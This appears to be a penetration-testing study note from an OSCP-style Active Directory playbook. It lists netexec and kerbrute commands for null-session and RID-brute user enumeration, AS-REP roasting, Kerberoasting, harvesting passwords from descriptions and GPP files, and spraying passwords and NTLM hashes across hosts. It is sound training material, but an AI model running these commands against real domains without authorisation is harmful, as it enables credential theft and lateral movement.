---
tags: [oscp, active-directory, enumeration]
aliases: [AD Enumeration, Domain Enumeration, Enumerate AD]
---

# :LiSearch: AD Enumeration

Back to [[00 - AD Playbook (Assumed Breach)]]

Turn a credential into a full picture of the domain: users, groups, shares, policy, and who can get where. Run this every time your identity changes. The "why" is in [[AD Concepts and Attack Flow]] and [[AD Enumeration Methodology]].

## :LiUnlock: Unauthenticated (No Creds Yet)

```bash
:: Host + domain + SMB signing, with no creds
nxc smb $DC

:: Null and guest sessions
nxc smb $DC -u '' -p ''

nxc smb $DC -u 'guest' -p ''

:: Walk SIDs to pull usernames even on a null/low session
nxc smb $DC -u '' -p '' --rid-brute

:: Confirm which usernames exist (different error for valid users)
kerbrute userenum -d $DOMAIN --dc $DC users.txt
```

## :LiKeyRound: Authenticated (The Core Routine)

```bash
:: Validate the cred
nxc smb $DC -u $USER -p "$PASS"

:: Lockout policy BEFORE any spraying
nxc smb $DC -u $USER -p "$PASS" --pass-pol

:: Users, groups, shares, logged-on users
nxc smb $DC -u $USER -p "$PASS" --users

nxc ldap $DC -u $USER -p "$PASS" --groups

nxc smb $DC -u $USER -p "$PASS" --shares

nxc smb $DC -u $USER -p "$PASS" --loggedon-users

:: Roastable accounts in one pass (LDAP)
nxc ldap $DC -u $USER -p "$PASS" --asreproast asrep.out

nxc ldap $DC -u $USER -p "$PASS" --kerberoasting kerb.out

:: Descriptions often hide passwords
nxc ldap $DC -u $USER -p "$PASS" -M get-desc-users
```

## :LiEye: What To Look For

```bash
nxc smb $DC -u $USER -p "$PASS" --users
```

- Read every **description** for passwords and hints #important
- Note **Role/Job** - who looks privileged (SysAdmin, IT, Backup)
- Ignore built-ins you cannot use: Administrator, Guest, krbtgt

```bash
nxc smb $DC -u $USER -p "$PASS" --shares
```

- Flag **custom shares** (ignore ADMIN$, C$, IPC$) #important
- READ on **SYSVOL/NETLOGON**: hunt GPP `cpassword` in Groups.xml
- A readable share may hold **ntds.dit + SYSTEM** = whole domain #important

```bash
nxc ldap $DC -u $USER -p "$PASS" --groups
```

- Who is in **Domain Admins / Administrators** (the goal)
- Who is in **Account Operators / Backup Operators / Server Operators / DnsAdmins** - these become DA in one step #important

Group abuse and ACL meaning: [[AD Objects, Groups and Trusts]].

## :LiList: Build Your Two Lists

```bash
:: Every username discovered - feeds roasting + spraying
nxc smb $DC -u $USER -p "$PASS" --users | awk '{print $5}' | grep -v '\[' > users.txt

:: Every AD host IP - feeds the sweep
:: add the DC and any member hosts you found with nmap
```

## :LiRadar: The Sweep (Run After Every New Cred)

```bash
:: Throw a credential at every host - (Pwn3d!) means local admin there
nxc smb targets.txt -u $USER -p "$PASS" --continue-on-success

nxc smb targets.txt -u $USER -H $NTHASH --continue-on-success
```

## :LiRepeat: Next

- Found a roastable account or a password to reuse: [[02 - Credential Access]]
- (Pwn3d!) on a host: [[04 - Lateral Movement]]
- Map the permission paths: [[06 - BloodHound]]
